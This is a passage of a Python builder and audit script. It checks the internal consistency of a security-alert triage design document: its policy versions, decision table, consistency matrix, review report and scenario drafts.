    """Rows (cells stripped of ** and backticks) of the first markdown table after the given heading, up to the next heading."""
    start = text.index(heading)
    nxt = re.search(r"^#{2,3} ", text[start + len(heading):], re.M)
    block = text[start: start + len(heading) + (nxt.start() if nxt else len(text))]
    rows = []
    for line in block.splitlines():
        if line.startswith("|") and not re.match(r"^\|[\s\-|:]+\|$", line):
            rows.append([c.strip().replace("**", "").replace("`", "") for c in line.strip().strip("|").split("|")])
    return rows[1:]   # drop the header row


def audit_doc() -> None:
    """Read-only consistency audit of the design document against itself, the stated invariants and the v8 drafts."""
    text = DESIGN_DOC.read_text(encoding="utf-8")
    problems, notes = [], []
    # any policy version token that is not the current version of its family is superseded (covers PROV-1.0, PROV-1.1, ...)
    for m in POLICY_TOKEN.finditer(text):
        if m.group(0) != CURRENT_BY_FAMILY[m.group(1)]:
            problems.append(f"superseded policy version referenced: {m.group(0)} at offset {m.start()}")
    sec5 = text[text.index("\n## 5."): text.index("\n## 6.")]
    for m in re.finditer(r"payload[- ]analysis", sec5, re.I):
        problems.append(f"payload analysis mentioned inside the active policies (section 5) at offset {m.start()}")
    # unsupported source semantics and unsupported domain matching inside the active policies
    for pat, why in [(r"Sysmon 15/29", "Sysmon 15 and 29 described as one generic hash record"),
                     (r"hash/size record", "generic 'file hash/size record'"),
                     (r"DNS answer", "DNS-answer TI matching (domain matching is out of scope)"),
                     (r"IP/domain", "IP/domain TI matching"),
                     (r"indicator_type \(ipv4 / domain", "domain indicator type")]:
        for m in re.finditer(pat, sec5):
            problems.append(f"unsupported claim in section 5 ({why}) at offset {m.start()}")
    if "Source-record semantics" not in sec5:
        problems.append("section 5 lacks the source-record semantics table")
    tc = [ln for ln in sec5.splitlines() if ln.startswith("| transfer confirmed |")]
    if len(tc) != 1 or "proxy" not in tc[0] or re.search(r"\bor (a|an) [^|]*hash", tc[0], re.I) \
            or "never confirms transfer" not in tc[0]:
        problems.append("the 'transfer confirmed' activity state must be defined once and must not accept a hash record")
    if not re.search(r"^\| download-linked M", sec5, re.M):
        problems.append("COMP table lacks the general download-linked compromise row")
    for k, v in POLICY_VERSIONS.items():
        if k != "status" and v not in text:
            problems.append(f"current policy version {v} not stated in the document")
    table = {}
    for r in md_table(text, "### 5.10"):
        if len(r) != 6:
            problems.append(f"decision-table row with {len(r)} cells: {r[:2]}"); continue
        rid, combo, v, c, t, path = r
        table[rid] = (v, c, t, path)
        if v not in VERDICTS or c not in COMPROMISE or t not in TRIAGE:
            problems.append(f"row {rid}: invalid output {v} / {c} / {t}"); continue
        exp_c = {"benign": {"none_observed"}, "insufficient_evidence": {"undetermined"}, "conflicting": {"undetermined"}}.get(v)
        if exp_c and c not in exp_c:
            problems.append(f"row {rid}: compromise {c} with verdict {v}")
        if v == "benign" and t != "low":
            problems.append(f"row {rid}: benign with triage {t}")
        if c in {"probable", "confirmed"} and t != "critical":
            problems.append(f"row {rid}: compromise {c} but triage {t}")
        if v in {"malicious", "conflicting"} and t not in {"high", "critical"} and not (v == "malicious" and c == "attempted" and "P1-only" in path):
            problems.append(f"row {rid}: D-17 violated ({v}, {c}, {t}, path {path})")
        if re.search(r"\bS[12]\b", path) and v != "benign" and t != "critical":
            problems.append(f"row {rid}: an unexplained S must be critical")
        if v == "malicious" and re.fullmatch(r"S2", path.strip()) and c != "undetermined":
            problems.append(f"row {rid}: S2 contact alone must give compromise undetermined (R-6)")
        if path.startswith(("S1 command-only", "S1 access-only")) and v == "malicious" and c != "attempted":
            problems.append(f"row {rid}: command-only or Sysmon-10-only S1 must give compromise attempted")
        if path.startswith("S1") and c in {"probable", "confirmed"} and "validated dump" not in path:
            problems.append(f"row {rid}: S1 reaches {c} without a validated dump artifact")
        if "download-linked" in path and v == "malicious" and c not in {"attempted", "probable", "confirmed"}:
            problems.append(f"row {rid}: download-linked M without a defined compromise level")
        if re.search(r"\bSP\b", path) and "alone" in path and v != "insufficient_evidence":
            problems.append(f"row {rid}: a suspicious pattern alone must not establish M")
    matrix = md_table(text, "### 5.12")
    used = set()
    for r in matrix:
        if len(r) != 4:
            problems.append(f"matrix row with {len(r)} cells: {r[:2]}"); continue
        rule, _stmt, case, expected = r
        want = tuple(x.strip() for x in expected.split("/"))
        if case.startswith("T:"):
            rid = case[2:]
            used.add(rid)
            if rid not in table:
                problems.append(f"matrix {rule}: unknown decision-table row {rid}"); continue
            got = table[rid][:3]
        elif re.fullmatch(r"D[1-5]", case):
            g = S[int(case[1]) - 1]["gold"]
            got = (g["verdict"], g["compromise_assessment"], g["triage_priority"])
        else:
            problems.append(f"matrix {rule}: unparsable case {case}"); continue
        if got != want:
            problems.append(f"matrix {rule} {case}: expected {want}, document/draft gives {got}")
    for rid in table:
        if rid not in used:
            notes.append(f"decision-table row {rid} is not referenced by the consistency matrix")
    # the manual review report: one entry per decision-table row with the same result (consistency only, not correctness)
    if REVIEW_DOC.exists():
        rv = REVIEW_DOC.read_text(encoding="utf-8")
        entries, cur = {}, None
        for line in rv.splitlines():
            h = re.match(r"^#### Row (\S+)", line)
            if h:
                cur = h.group(1)
                continue
            r_ = re.match(r"^\*\*Result:\*\* (.+)$", line)
            if r_ and cur:
                entries[cur] = tuple(x.strip() for x in r_.group(1).replace("`", "").split("/"))
                cur = None
        for rid, row in table.items():
            if rid not in entries:
                problems.append(f"review report has no entry for row {rid}")
            elif entries[rid] != row[:3]:
                problems.append(f"review report row {rid}: {entries[rid]} != table {row[:3]}")
        for rid in entries:
            if rid not in table:
                problems.append(f"review report entry {rid} is not a decision-table row")
        notes.append(f"review report entries: {len(entries)} (agreement of results only; the derivations are a manual review)")
    else:
        problems.append(f"review report missing: {REVIEW_DOC.name}")
    # decision 4: EDR-dependent rows are tagged; decision 5 / CTX-1.5: signature-dependent rows are tagged
    for rid, row in table.items():
        combo = next(r[1] for r in md_table(text, "### 5.10") if r[0] == rid)
        if "EDR" in combo and "EDR-dependent" not in row[3]:
            problems.append(f"row {rid} uses EDR evidence but is not tagged EDR-dependent")
        if re.search(r"vendor list", combo) and row[0] == "benign" and "signature-dependent" not in row[3]:
            problems.append(f"row {rid} relies on vendor-list mitigation (needs an admissible signature source) but is not tagged")
    t1 = [ln for ln in sec5.splitlines() if ln.startswith("| **T1 critical** |")]
    if len(t1) != 1 or "downloaded/delivered" in t1[0]:
        problems.append("T1 must define the SP-execution condition on a download's activity state only (no 'downloaded/delivered')")
    if re.search(r"observed credential access", sec5):
        problems.append("COMP transitions still treat observed credential access as an outcome (decision 2)")
    if ("belong to **exactly one** process identity" not in sec5 or "ambiguous attribution fails closed" not in sec5
            or "**unambiguously** attributed" not in sec5):
        problems.append("section 5 lacks the fail-closed proxy-attribution rule (decision 6)")
    for state in ("| file created |", "| content hash recorded |"):
        if state not in sec5:
            problems.append(f"COMP activity-state table lacks the separate state {state.strip('| ')} (decision 7)")
    if "## 16. Implementation-readiness checklist" not in text:
        problems.append("the implementation-readiness checklist (section 16) is missing")
    if "### 14.1 Blockers" not in text:
        problems.append("the blocker register (section 14.1) is missing")
    for tag, want_c in [("download-linked attempted", "attempted"), ("download-linked probable", "probable"),
                        ("download-linked confirmed", "confirmed"), ("unrelated download", "undetermined")]:
        rows_ = [rid for rid, row in table.items() if tag in row[3]]
        if not rows_:
            problems.append(f"no decision-table row demonstrates '{tag}'")
        for rid in rows_:
            if table[rid][1] != want_c:
                problems.append(f"row {rid} ('{tag}') gives compromise {table[rid][1]}, expected {want_c}")
    facts = row_8g_construction()
    for k, v_ in facts.items():
        if not v_:
            problems.append(f"row 8g construction not reachable: {k}")
    if "8g" not in table:
        problems.append("decision table lacks row 8g")
    failed = [n for n, got, want in source_semantic_checks() if got != want]
    for n in failed:
        problems.append(f"source-semantic check failed: {n}")
    notes.append(f"row 8g construction facts: {sum(facts.values())}/{len(facts)} hold; source-semantic checks run: "
                 f"{len(source_semantic_checks())}")
    drafts_in_matrix = {r[2] for r in matrix if len(r) == 4 and re.fullmatch(r"D[1-5]", r[2])}
    for i in range(1, 6):
        if f"D{i}" not in drafts_in_matrix:
            problems.append(f"draft D{i} has no consistency-matrix row")
    # repetition aggregation spec (section 9): majority / unstable and median must be deterministic and order-free
    import itertools

    def majority(xs):
        best = [v for v in set(xs) if xs.count(v) >= 2]
        return best[0] if best else "unstable"
    for trip in itertools.product(sorted(VERDICTS), repeat=3):
        outs = {majority(list(p)) for p in itertools.permutations(trip)}
        if len(outs) != 1:
            problems.append(f"majority not permutation-invariant for {trip}")
    for trip in itertools.product(TRIAGE_ORDER, repeat=3):
        outs = {sorted(p, key=TRIAGE_ORDER.index)[1] for p in itertools.permutations(trip)}
        if len(outs) != 1:
            problems.append(f"median triage not permutation-invariant for {trip}")
    print(f"decision-table rows: {len(table)}; consistency-matrix rows: {len(matrix)}; drafts covered: {sorted(drafts_in_matrix)}")
    print("SCOPE: this audit checks document CONSISTENCY (versions, invariants, table/matrix/review/draft agreement). It does not "
          "test policy correctness: the policies are not implemented.")
    for n in notes:
        print("NOTE:", n)
    for p in problems:
        print("PROBLEM:", p)
    if problems:
        raise SystemExit(f"AUDIT FAILED: {len(problems)} problem(s)")
    print("AUDIT OK: no superseded versions; decision table satisfies the COMP/TRIAGE invariants; matrix agrees with the table "
          "and with the v8 drafts; repetition aggregation is permutation-invariant over all 64 verdict and 64 triage triples")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--check", action="store_true")
    ap.add_argument("--force", action="store_true")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--audit-doc", action="store_true")
    a = ap.parse_args()
    check_prior_versions()
    check_only_d4_changed_from_v7()
    new = TEXT.encode("utf-8")
    if a.selftest:
        selftest()
        return
    if a.audit_doc:
        audit_doc()
        return
    if a.check:
        old = OUT.read_bytes() if OUT.exists() else None
        if old != new:
            raise SystemExit(f"CHECK FAILED: {OUT.name} differs from a fresh build (content was altered or the builder changed)")
        print("CHECK OK", OUT.name, "sha256:", hashlib.sha256(new).hexdigest()[:16], "| prior versions unchanged:", ", ".join(PRIOR))
        return
    write_guarded(OUT, new, a.force)
    assert json.loads(OUT.read_text(encoding="utf-8")) == json.loads(TEXT)
    print(OUT, "sha256:", hashlib.sha256(new).hexdigest()[:16], "scenarios:", len(S),
          "events:", sum(len(s["events"]) for s in S), "telemetry groups:", sum(len(s["telemetry_groups"]) for s in S),
          "context records:", sum(len(s["context_records"]) for s in S))


if __name__ == "__main__":
    main()
